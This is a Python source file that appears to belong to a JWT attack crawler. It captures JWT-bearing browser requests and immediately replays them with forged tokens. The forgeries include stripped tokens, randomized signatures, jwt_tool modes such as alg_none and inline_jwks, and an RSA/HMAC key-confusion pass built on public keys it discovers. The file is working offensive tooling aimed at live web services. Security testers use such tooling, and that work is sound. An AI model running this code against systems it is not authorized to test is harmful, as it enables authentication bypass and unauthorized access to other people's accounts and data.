#!/usr/bin/env python3
"""
attack_runner.py - orchestrates jwt_tool attacks + replays as soon as tokens are seen.
"""

from __future__ import annotations

import base64
import json
import os
import secrets
from typing import Any, Dict, List
import logging

from config import get_host_data_files
from jwt_tool_wrapper import run_jwt_tool
from replay_utils import replay_request, cap_to_har_entry, cap_to_har_entry_for_attack
from key_recovery import discover_all_public_keys
from key_confusion_attack import run_key_confusion_attack


def _get_logger() -> logging.Logger:
    """Get logger instance."""
    return logging.getLogger("jwt_crawler")


def _strip_response_bodies(results: Dict[str, Any]) -> Dict[str, Any]:
    """
    Return a deep copy of results with response_body and response_headers
    removed from all replay entries. This keeps the JSON file small while
    the full responses are preserved in the HAR files.
    """
    import copy
    cleaned = copy.deepcopy(results)
    for capture in cleaned.get("captures", []):
        for replay in capture.get("replays", []):
            replay.pop("response_body", None)
            replay.pop("response_headers", None)
    return cleaned


def _annotate_har_entries(entries: List[Dict[str, Any]]) -> List[Dict[str, Any]]:
    """
    Inject an incremental entry index (0..N) into every HAR entry so analysts
    can refer to entries by a stable numeric ID per file.
    """
    for idx, entry in enumerate(entries):
        entry["_entry_id"] = idx
        prefix = f"[entry_id={idx}] "
        comment = entry.get("comment") or ""
        if comment.startswith("[entry_id="):
            # Strip any previous annotation to avoid stacking prefixes
            parts = comment.split("] ", 1)
            comment = parts[1] if len(parts) == 2 else ""
        entry["comment"] = f"{prefix}{comment}".rstrip()
    return entries


def _randomize_signature(token: str) -> str:
    """
    Return a new JWT with header and payload unchanged but the signature
    replaced by random bytes of the same decoded length, re-encoded in
    base64url (no padding) to preserve the original format.
    """
    parts = token.split(".")
    if len(parts) != 3:
        raise ValueError(f"Expected 3-part JWT, got {len(parts)} parts")

    orig_sig_b64 = parts[2]

    # Decode original signature to find its byte length.
    # base64url may lack padding; add it back for decoding.
    padded = orig_sig_b64 + "=" * (-len(orig_sig_b64) % 4)
    sig_bytes_len = len(base64.urlsafe_b64decode(padded))

    # Generate random bytes of the same length and encode without padding
    random_sig = base64.urlsafe_b64encode(secrets.token_bytes(sig_bytes_len)).rstrip(b"=").decode("ascii")

    return f"{parts[0]}.{parts[1]}.{random_sig}"


class AttackRunner:
    """
    Keeps track of captured JWT-bearing requests and runs attacks
    immediately when a new capture is registered.
    """

    def __init__(self) -> None:
        self.captures: List[Dict[str, Any]] = []
        self.results: Dict[str, Any] = {
            "tokens": [],
            "captures": [],
        }
        # attack_name -> list[HAR entry]
        # e.g. "ORIGINAL", "WITHOUT_JWT", "RANDOM_SIGNATURE", "alg_none", "inline_jwks", ...
        self.har_entries_by_attack: Dict[str, List[Dict[str, Any]]] = {}
        # Track pending attacks to ensure context stays alive until all complete
        self.pending_attacks: int = 0
        self.attack_queue_closed: bool = False

    def _add_har_entry(self, attack_name: str, entry: Dict[str, Any]) -> None:
        self.har_entries_by_attack.setdefault(attack_name, []).append(entry)

    def register_and_attack(self, page, cap: Dict[str, Any]) -> None:
        """
        Store a capture and immediately run:
          1) original request replay
          2) jwt_tool exploits that do not require a public key
          3) replay each resulting variant token

        Assigns a stable integer jwt_id to each captured token so it can be
        easily correlated with attacks.
        """
        # Don't start new attacks if queue is closed
        if self.attack_queue_closed:
            logger = _get_logger()
            logger.debug(f"Attack queue closed, skipping new attack")
            return
        
        # Get the context for API requests - this is more reliable than the page
        # since the context can make requests even if the page navigates/closes
        try:
            context = page.context
        except Exception as e:
            print(f"[!] Cannot access browser context; skipping attack: {e}")
            return

        # Mark attack as pending before executing
        self.pending_attacks += 1
        logger = _get_logger()
        logger.debug(f"Starting attack, pending count: {self.pending_attacks}")
        
        try:
            # Execute attack synchronously
            self._execute_attack(context, cap)
        finally:
            # Decrement pending counter when attack completes
            self.pending_attacks -= 1
            logger.debug(f"Attack completed, pending count: {self.pending_attacks}")

    def _execute_attack(self, context, cap: Dict[str, Any]) -> None:
        """Internal method that executes the actual attack logic."""
        logger = _get_logger()
        
        # Assign numeric ID for this JWT (1-based)
        idx = len(self.captures) + 1
        cap["jwt_id"] = idx
        self.captures.append(cap)

        tok = cap["jwt"]

        logger.info(f"Processing token #{idx}")
        logger.debug(f"  Path: {cap.get('path')}")
        logger.debug(f"  Token (truncated): {tok[:40]}...")

        entry: Dict[str, Any] = {
            "jwt_id": idx,
            "token": tok,
            "jwt_location": cap.get("jwt_location"),
            "request": {
                "url": cap["url"],
                "path": cap["path"],
                "method": cap["method"],
            },
            "jwt_tool": {},
            "replays": [],
        }

        # 1) Plain replay of the original token
        orig_label = "ORIGINAL"
        orig_res = replay_request(context, cap, tok, label=orig_label)
        entry["replays"].append(orig_res)
        # HAR entry for ORIGINAL replay with real HTTP status
        orig_har = cap_to_har_entry_for_attack(cap, orig_res)
        self._add_har_entry("ORIGINAL", orig_har)

        # 2) Without JWT token (control test to verify JWT is actually required)
        # Remove only the specific header/cookie/parameter that carried the JWT
        nojwt_label = "WITHOUT_JWT"
        nojwt_res = replay_request(context, cap, "", label=nojwt_label, remove_jwt_source=True)
        entry["replays"].append(nojwt_res)
        # HAR entry for WITHOUT_JWT replay (JWT source removed)
        nojwt_har = cap_to_har_entry_for_attack(cap, nojwt_res, remove_jwt_source=True)
        self._add_har_entry("WITHOUT_JWT", nojwt_har)

        # 3) Random signature (same length, random bytes) to check signature validation
        try:
            random_sig_token = _randomize_signature(tok)
            randsig_label = "RANDOM_SIGNATURE"
            randsig_res = replay_request(context, cap, random_sig_token, label=randsig_label)
            entry["replays"].append(randsig_res)
            randsig_har = cap_to_har_entry_for_attack(cap, randsig_res)
            self._add_har_entry("RANDOM_SIGNATURE", randsig_har)
        except Exception as e:
            logger.error(f"Failed to generate random signature token: {e}")

        # 4) jwt_tool modes that do NOT require a public key
        try:
            variants, variant_labels, attack_mode_names = run_jwt_tool(tok)
            entry["jwt_tool"] = {
                "attack_modes_attempted": attack_mode_names,              # all modes attempted
                "variants_generated": len(variants),                      # successful mutations only
                "variant_labels": variant_labels,                         # mode name per variant
                "note": "Some modes may fail if token signature cannot be bypassed (RSA, ECDSA)"
            }
            if len(variants) == 0:
                logger.info(f"Token #{idx}: jwt_tool attempted all {len(attack_mode_names)} modes but generated 0 mutated tokens")
                logger.info(f"    Check jwt_tool stderr in debug logs for possible runtime errors")
            else:
                logger.info(f"✓ Token #{idx}: Generated {len(variants)} mutated tokens from {len(attack_mode_names)} attack modes")
        except Exception as e:
            logger.error(f"Failed to run jwt_tool: {e}")
            variants = []
            variant_labels = []
            entry["jwt_tool"] = {
                "attack_modes_attempted": [],
                "variants_generated": 0,
                "variant_labels": [],
                "error": str(e),
            }

        # 5) Replay each mutated token with a descriptive label
        for i, (vt, mode_name) in enumerate(zip(variants, variant_labels), 1):
            # Example labels: "alg_none #1", "inline_jwks #2", ...
            label = f"{mode_name} #{i}"
            res = replay_request(context, cap, vt, label=label)
            entry["replays"].append(res)

            # HAR entry for this specific attack mode (grouped by mode_name)
            attack_key = mode_name
            har_entry = cap_to_har_entry_for_attack(cap, res)
            self._add_har_entry(attack_key, har_entry)

        # Track tokens + IDs for easy correlation in JSON
        self.results["tokens"].append(tok)
        self.results.setdefault("token_ids", []).append(idx)
        self.results["captures"].append(entry)

    def wait_for_pending_attacks(self, timeout_ms: int = 30000) -> bool:
        """
        Check that all pending attacks have completed.

        Since register_and_attack() executes synchronously, pending_attacks
        should always be 0 by the time this is called.  The method is kept
        as a safety-net assertion.

        Returns:
            True if all attacks completed, False if any are still pending.
        """
        logger = _get_logger()
        if self.pending_attacks > 0:
            logger.error(f"Unexpected pending attacks: {self.pending_attacks}")
            return False
        logger.info(f"All attacks completed successfully")
        return True

    def run_key_confusion_pass(self, context, host: str) -> None:
        """
        Second-pass attack: discover the target's RSA public key,
        then run algorithm confusion on all captured tokens.

        Must be called after all standard attacks are complete so that
        self.captures contains all collected tokens.
        """
        logger = _get_logger()

        if not self.captures:
            logger.debug("No captures for key confusion pass")
            return

        # Collect all tokens for key recovery
        all_tokens = [cap["jwt"] for cap in self.captures]

        # Use host data dir for storing recovered keys
        host_files = get_host_data_files()
        key_dir = os.path.join(os.path.dirname(host_files["results"]), "keys")

        logger.info(f"Key confusion pass: attempting public key discovery for {host}")
        discovered_keys = discover_all_public_keys(host, all_tokens, key_dir)

        if not discovered_keys:
            logger.info(f"Key confusion pass: could not discover public key for {host}, skipping")
            return

        verified_count = sum(1 for k in discovered_keys if k.verified)
        tls_count = sum(1 for k in discovered_keys if k.is_tls)
        logger.info(
            f"Key confusion pass: found {len(discovered_keys)} public key(s) "
            f"({verified_count} verified, {tls_count} from TLS), "
            f"generating attack variants"
        )

        confusion_count = 0
        for key_idx, key in enumerate(discovered_keys):
            pem_path = key.pem_path
            key_source = key.source
            status = "VERIFIED" if key.verified else "UNVERIFIED"
            tls_tag = " [TLS]" if key.is_tls else ""
            logger.info(
                f"Key confusion pass: attacking with key #{key_idx + 1} "
                f"({key_source}) [{status}]{tls_tag}"
            )

            for cap in self.captures:
                tok = cap["jwt"]
                jwt_id = cap.get("jwt_id", "?")

                variants = run_key_confusion_attack(tok, pem_path)
                if not variants:
                    continue

                # Add key source suffix to label when multiple keys
                key_suffix = f"_key{key_idx}" if len(discovered_keys) > 1 else ""

                for mutated_token, label in variants:
                    full_label = f"{label}{key_suffix}"
                    res = replay_request(
                        context, cap, mutated_token,
                        label=f"{full_label} (jwt#{jwt_id})"
                    )

                    # Store in results
                    for entry in self.results.get("captures", []):
                        if entry.get("jwt_id") == jwt_id:
                            entry["replays"].append(res)
                            break

                    # HAR entry grouped by attack label
                    har_entry = cap_to_har_entry_for_attack(cap, res)
                    self._add_har_entry(full_label, har_entry)
                    confusion_count += 1

        logger.info(
            f"Key confusion pass: replayed {confusion_count} variants "
            f"across {len(self.captures)} tokens using {len(discovered_keys)} key(s)"
        )

    def save_to_disk(self) -> None:
        """
        Dump captures + attack results to JSON/CSV + synthetic HAR.

        NOTE: we do NOT store jwt_tool raw_output or create jwt_tokens.txt.
        """
        logger = _get_logger()
        
        # Mark queue as closed to prevent new attacks from starting
        self.attack_queue_closed = True
        
        # Get dynamic file paths (always needed, even if no captures)
        host_files = get_host_data_files()
        found_reqs_file = host_files["found_reqs"]
        results_file = host_files["results"]
        jwt_har_file = host_files["jwt_har"]
        
        # Always write results file, even if empty (ensures file is overwritten with current state)
        cleaned_results = _strip_response_bodies(self.results)
        with open(results_file, "w", encoding="utf-8") as f:
            json.dump(cleaned_results, f, indent=2)
        logger.info(f"Saved attack results ({len(self.results.get('captures', []))} captures) to {results_file}")
        
        if not self.captures:
            logger.warning("No JWT captures to save to found_requests or HAR files.")
            return

        # Raw captures (with decoded payload) for offline analysis
        with open(found_reqs_file, "w", encoding="utf-8") as f:
            json.dump(self.captures, f, indent=2)
        logger.info(f"Saved {len(self.captures)} captured JWT-bearing requests to {found_reqs_file}")

        # HAR with one entry per JWT-bearing request (original capture only).
        # Response is synthetic here because we did not record the original
        # browser response, only the replay results.
        raw_entries = [cap_to_har_entry(c) for c in self.captures]
        _annotate_har_entries(raw_entries)

        har_log = {
            "log": {
                "version": "1.2",
                "creator": {"name": "playwright_jwt_mutate_live", "version": "1.0"},
                "browser": {"name": "playwright", "version": "n/a"},
                "pages": [],
                "entries": raw_entries,
            }
        }
        with open(jwt_har_file, "w", encoding="utf-8") as f:
            json.dump(har_log, f, indent=2)
        logger.info(f"Saved HAR with {len(self.captures)} JWT-bearing requests to {jwt_har_file}")

        # HAR per attack type (ORIGINAL, WITHOUT_JWT, alg_none, inline_jwks, ...)
        if self.har_entries_by_attack:
            base, ext = os.path.splitext(jwt_har_file)
            if not ext:
                ext = ".har"

            for attack_name, entries in self.har_entries_by_attack.items():
                if not entries:
                    continue
                _annotate_har_entries(entries)
                safe_name = attack_name.lower().replace(" ", "_")
                attack_har_path = f"{base}_{safe_name}{ext}"
                attack_har_log = {
                    "log": {
                        "version": "1.2",
                        "creator": {"name": "playwright_jwt_mutate_live", "version": "1.0"},
                        "browser": {"name": "playwright", "version": "n/a"},
                        "pages": [],
                        "entries": entries,
                    }
                }
                with open(attack_har_path, "w", encoding="utf-8") as f:
                    json.dump(attack_har_log, f, indent=2)
                logger.info(
                    f"Saved HAR for attack '{attack_name}' "
                    f"with {len(entries)} entries to {attack_har_path}"
                )


